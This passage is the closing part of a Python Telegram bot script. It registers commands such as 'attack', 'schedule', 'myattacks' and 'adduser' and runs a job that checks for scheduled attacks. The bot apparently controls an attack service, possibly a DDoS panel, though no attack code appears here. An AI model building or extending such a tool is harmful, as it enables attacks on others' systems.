    application.add_handler(CommandHandler("attack", attack_command))
    application.add_handler(CommandHandler("stop", stop_command))
    application.add_handler(CommandHandler("status", status_command))
    application.add_handler(CommandHandler("logs", logs_command))
    application.add_handler(CommandHandler("adduser", adduser_command))
    application.add_handler(CommandHandler("removeuser", removeuser_command))
    application.add_handler(CommandHandler("myattacks", myattacks_command))
    application.add_handler(CommandHandler("schedule", schedule_command))
    application.add_handler(CommandHandler("broadcast", broadcast_command))
    application.add_handler(CommandHandler("stats", stats_command))
    
    # Register callback handler
    application.add_handler(CallbackQueryHandler(button_callback))
    
    # Register error handler
    application.add_error_handler(error_handler)
    
    # Set up scheduled attack checker
    job_queue = application.job_queue
    if job_queue:
        job_queue.run_repeating(check_scheduled_attacks, interval=30, first=10)
    
    logger.info("Bot started successfully!")
    print("🤖 Bot is running... Press Ctrl+C to stop.")
    
    # Start polling
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        logger.info("Bot stopped by user.")
        sys.exit(0)
    except Exception as e:
        logger.error(f"Fatal error: {e}")
        sys.exit(1)